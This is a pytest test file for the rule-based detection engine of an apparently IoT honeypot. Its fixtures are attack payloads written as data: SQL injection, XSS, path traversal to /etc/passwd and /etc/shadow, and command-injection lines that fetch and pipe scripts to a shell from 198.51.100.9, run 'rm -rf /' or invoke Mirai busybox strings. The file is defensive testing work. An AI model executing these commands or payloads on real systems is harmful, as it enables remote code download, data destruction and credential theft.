import pytest

from backend.config import Settings
from backend.core.detection import History, evaluate, rule_catalogue, severity_for

S = Settings()


def ev(protocol="HTTP", endpoint="/", method="GET", payload=""):
    return {"protocol": protocol, "endpoint": endpoint, "method": method,
            "payload": payload}


def detect(history=None, **kw):
    return evaluate(ev(**kw), history or History(), S)


@pytest.mark.parametrize("payload", [
    "query=id=1' OR '1'='1",
    "query=id=1%27%20OR%20%271%27%3D%271",                  # percent-encoded
    "query=id=1%2527%2520OR%25201%253D1",                   # double-encoded
    "q=1 UNION SELECT username, password FROM users",
    "q=1; DROP TABLE users",
    "name=admin'--",
    "id=1 AND SLEEP(5)",
])
def test_sql_injection_detected(payload):
    d = detect(payload=payload)
    assert "HG-SQL-001" in d.rule_ids
    assert d.attack_type == "sql_injection_attempt" and d.risk_score == 80
    assert d.severity == "high"


@pytest.mark.parametrize("payload", [
    "cmd=ping 1.1.1.1; cat /etc/passwd",
    "x=1 && wget http://198.51.100.9/a.sh",
    "curl http://198.51.100.9/x | sh",
    "/bin/busybox MIRAI",
    "data=$(id)",
    "rm -rf /",
    "data=wget\\x20http://198.51.100.9/a",                  # firmware \xNN escape
])
def test_command_injection_detected(payload):
    d = detect(payload=payload)
    assert d.attack_type == "command_injection_attempt"
    assert d.risk_score == 90 and d.severity == "critical"


def test_path_traversal_in_endpoint_or_payload():
    assert detect(endpoint="/../../etc/passwd").attack_type == "path_traversal_attempt"
    assert detect(payload="query=file=..%2f..%2fetc%2fshadow").attack_type == \
        "path_traversal_attempt"


def test_xss_detected():
    d = detect(payload="query=q=<script>alert(1)</script>")
    assert d.attack_type == "xss_attempt" and d.severity == "medium"


@pytest.mark.parametrize("payload", [
    "",
    "qos=0&retain=0&len=6&data=unlock",
    "temperature=21.5;humidity=40",          # a bare ';' is not an attack
    "result=accepted&level=4&clean=1&keepalive=60&client_id=sensor-12",
    "note=rock and roll",
    "query=page=2&sort=name",
])
def test_benign_content_is_not_flagged(payload):
    d = detect(protocol="MQTT", endpoint="home/t", method="PUBLISH",
               payload=payload)
    assert d.rule_ids == [] and d.attack_type == "unknown"
    assert d.risk_score == 10 and d.severity == "low"


def test_credentials_with_and_without_stored_password():
    for payload in ("username=root&password=toor",
                    "attempt=1&result=rejected&username=root&password_len=4"):
        d = detect(protocol="TELNET", endpoint="telnet/login", method="LOGIN",
                   payload=payload)
        assert d.attack_type == "credential_attempt" and d.risk_score == 60


def test_sensitive_http_paths():
    for path in ("/admin", "/admin/", "/Admin/Login", "/cgi-bin/luci", "/.env"):
        assert "HG-HTTP-PATH-001" in detect(endpoint=path).rule_ids, path
    assert detect(endpoint="/administrator-guide.html").rule_ids == []
    # the same text on another protocol is a topic, not an HTTP path
    assert detect(protocol="MQTT", endpoint="/admin", method="PUBLISH").rule_ids == []


def test_mqtt_wildcard_subscription():
    d = detect(protocol="MQTT", endpoint="#", method="SUBSCRIBE",
               payload="filters=#,home/+/temp")
    assert d.attack_type == "mqtt_wildcard_subscription" and d.risk_score == 55
    d = detect(protocol="MQTT", endpoint="home/+/temp", method="SUBSCRIBE",
               payload="filters=home/+/temp")
    assert d.rule_ids == []


def test_telnet_command_and_escalation_to_command_injection():
    d = detect(protocol="TELNET", endpoint="telnet/command", method="COMMAND",
               payload="ls -la")
    assert d.attack_type == "telnet_command" and d.risk_score == 50
    d = detect(protocol="TELNET", endpoint="telnet/command", method="COMMAND",
               payload="cd /tmp; wget http://198.51.100.9/bot; chmod 777 bot")
    assert d.attack_type == "command_injection_attempt"
    assert d.rule_ids[:2] == ["HG-CMD-001", "HG-TELNET-CMD-001"]


def test_protocol_violation_and_connection_probe():
    d = detect(protocol="MQTT", endpoint="mqtt/violation", method="MALFORMED",
               payload="reason=publish_flags&packet_type=3")
    assert d.attack_type == "protocol_violation" and d.severity == "low"
    d = detect(protocol="TELNET", endpoint="telnet/connection", method="TCP",
               payload="reason=no_login")
    assert d.attack_type == "connection_probe" and d.risk_score == 10


def test_brute_force_threshold_is_exact_and_configurable():
    login = dict(protocol="TELNET", endpoint="telnet/login", method="LOGIN",
                 payload="username=root&password_len=4")
    below = detect(history=History(credential_events=3), **login)
    assert "HG-BRUTE-001" not in below.rule_ids
    at = detect(history=History(credential_events=4), **login)      # 5th attempt
    assert at.attack_type == "brute_force_attempt" and at.risk_score == 85
    assert "5 credential attempts" in at.reasons[0]

    strict = Settings(brute_threshold=2)
    d = evaluate(ev(**login), History(credential_events=1), strict)
    assert d.attack_type == "brute_force_attempt"
    # history only counts when this event is itself a credential attempt
    assert "HG-BRUTE-001" not in detect(
        history=History(credential_events=50)).rule_ids


def test_repeated_violations_and_rate_thresholds():
    bad = dict(protocol="MQTT", method="MALFORMED", payload="reason=x")
    assert "HG-VIOL-001" not in detect(history=History(violations=1), **bad).rule_ids
    d = detect(history=History(violations=2), **bad)
    assert d.attack_type == "repeated_protocol_violations" and d.risk_score == 65

    assert "HG-RATE-001" not in detect(history=History(events=18)).rule_ids
    d = detect(history=History(events=19))
    assert d.attack_type == "high_event_rate" and d.severity == "high"


def test_highest_risk_rule_names_the_event_and_all_rules_are_listed():
    d = detect(endpoint="/admin/login", method="POST",
               payload="username=admin&password=x' OR '1'='1")
    assert d.attack_type == "sql_injection_attempt"
    assert d.rule_ids == ["HG-SQL-001", "HG-CRED-001", "HG-HTTP-PATH-001"]
    assert len(d.reasons) == 3


def test_severity_bands():
    assert [severity_for(r) for r in (0, 39, 40, 69, 70, 89, 90, 100)] == [
        "low", "low", "medium", "medium", "high", "high", "critical", "critical"]


def test_catalogue_lists_every_rule_id_once():
    ids = [r["rule_id"] for r in rule_catalogue()]
    assert len(ids) == len(set(ids)) == 13
